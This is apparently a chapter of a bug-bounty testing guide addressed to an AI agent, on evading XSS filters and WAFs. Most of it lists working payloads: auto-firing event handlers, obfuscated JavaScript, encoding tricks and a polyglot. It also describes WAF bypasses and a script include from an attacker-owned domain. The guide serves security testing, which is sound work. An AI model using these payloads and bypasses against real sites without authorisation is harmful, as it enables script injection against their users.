# 06 · Filter & WAF evasion

First find WHAT is blocked: tag name, event name, `javascript:`, parentheses, keywords
like `alert`, or length. Probe one element at a time (`<xss>` alone, then `onfocus=` alone,
then `alert` alone) through Caido Replay. Don't spray. Keep the request count low; WAFs
ban IPs.

## Uncommon tags and events (blacklists miss them; PortSwigger XSS cheat sheet has the full matrix)
- Custom/unknown tags work with focus: `<xss id=x tabindex=1 autofocus onfocus=alert(1)>`, or
  link to `#x` so focus happens on load.
- Auto-firing without interaction:
  `<svg onload>`, `<body onload/onpageshow/onresize>`, `<img src=x onerror>`,
  `<video><source onerror>`, `<audio src=x onerror>`, `<input autofocus onfocus>`,
  `<details open ontoggle>`, `<select autofocus onfocus>`, `<textarea autofocus onfocus>`,
  `<iframe onload>`, `<object data=x onerror>`, `<marquee onstart>` (legacy),
  `<svg><animate onbegin=alert(1) attributeName=x dur=1s>`, `<svg><set onbegin=... attributeName=x>`,
  `<svg><discard onbegin=...>`.
- CSS-animation events: `<style>@keyframes x{}</style><xss style="animation-name:x" onanimationstart=alert(1)>`
  (also `onanimationend`, `onanimationiteration`, `ontransitionend`, `ontransitionrun`).
- Newer events: `onbeforetoggle`/`ontoggle` with the `popover` attribute
  (`<xss popover id=p onbeforetoggle=alert(1)>` plus a trigger `<button popovertarget=p>`),
  `oncontentvisibilityautostatechange` with `style="content-visibility:auto"` (Chrome,
  fires automatically), `onscrollend`, `onfocusin`, `onpointerrawupdate`,
  `onbeforeinput`, `onsecuritypolicyviolation` (fires automatically when your blocked
  inline thing triggers a CSP violation).
- Interaction-only (lower severity): `onmouseover`, `onclick`, `oncopy`, `onpaste`, and
  `accesskey`-based ones.

## Separators and syntax quirks
- Between tag name and attribute: `/`, `%09`, `%0a`, `%0c`, `%0d`: `<svg/onload=alert(1)>`,
  `<img%0asrc=x%0aonerror=alert(1)>`.
- Attribute without quotes or spaces: `<svg/onload=alert(1)//`.
- Unclosed tags: `<svg onload=alert(1)//`, `<img src=x onerror=alert(1) x=`.
- Mixed case `<sVg OnLoAd>`; extra `<` like `<<script>`; tags split across a filter that
  strips once: `<scr<script>ipt>`.
- Back-ticks for attribute values in old IE only; ignore them.

## Hiding the JS
- No `alert` keyword: `print()`, `confirm`, `prompt`, `top['al'+'ert'](1)`,
  `window[atob('YWxlcnQ=')](1)`, `self[/al/.source+/ert/.source](1)`,
  `[].constructor.constructor('ale'+'rt(1)')()`, `eval(atob('...'))`,
  `import('data:text/javascript,alert(1)')` (CSP permitting), `location='javascript:alert%281%29'`.
- No parentheses: ``alert`1` ``, `onerror=alert;throw 1`, `[1].map(alert)`,
  `Reflect.apply.call` patterns, `new Function` with template literal.
- No quotes: `String.fromCharCode(...)`, `/text/.source`, `` `tpl` ``, `atob(name)` with the
  payload in `window.name` (set from your PoC page; this also shortens payloads a lot).
- HTML entities inside event handlers: `onerror=&#97;lert(1)`, `&#x61;`, `&#0000097;`, and
  newer named entities (`&lpar;` `&rpar;` `&colon;` `&NewLine;` `&Tab;`).
- JS unicode escapes in identifiers: `alert(1)`, `\u{61}lert(1)`.
- `javascript:` obfuscation: `java%0ascript:`, `&#x6A;avascript:`, `javascript&colon;`,
  leading `%20%01`.

## Length limits
- `<svg onload=eval(name)>` plus the payload in `window.name` from the PoC page.
- `<script src=//xx.xx>` with a short domain you own (only for blind/stored proof with
  the human's collector).
- Split across multiple reflected params or fields: comment out the junk between them
  (`a=<svg onload='/*` ... `b=*/alert(1)'>`).
- `location.hash` trick: `eval(location.hash.slice(1))` and put the code in the fragment
  (the fragment is never sent to the server/WAF).

## WAF-specific
- Most WAFs inspect the query string/body but NOT the fragment, the path, some headers,
  or JSON/XML/multipart bodies equally. Move the payload: query → path, body →
  multipart, `application/x-www-form-urlencoded` → JSON (if the app accepts both),
  parameter pollution (`q=safe&q=<payload>`, where the back end takes the last value).
- Charset or encoding the WAF doesn't decode but the app does (double URL-encoding,
  overlong UTF-8, unicode normalization; chapter 05).
- Oversize the body: many WAFs only inspect the first N KB (commonly 8–128 KB). Pad the
  request before the payload. Use this sparingly and say so in the report.
- A WAF bypass alone isn't a bug. The XSS underneath is.

## Polyglots (for first contact with unknown contexts, then refine)
- `jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert()//>\x3e`
  (0xSobky). It covers many contexts at once, but it's noisy and WAF-triggering, so use it rarely.
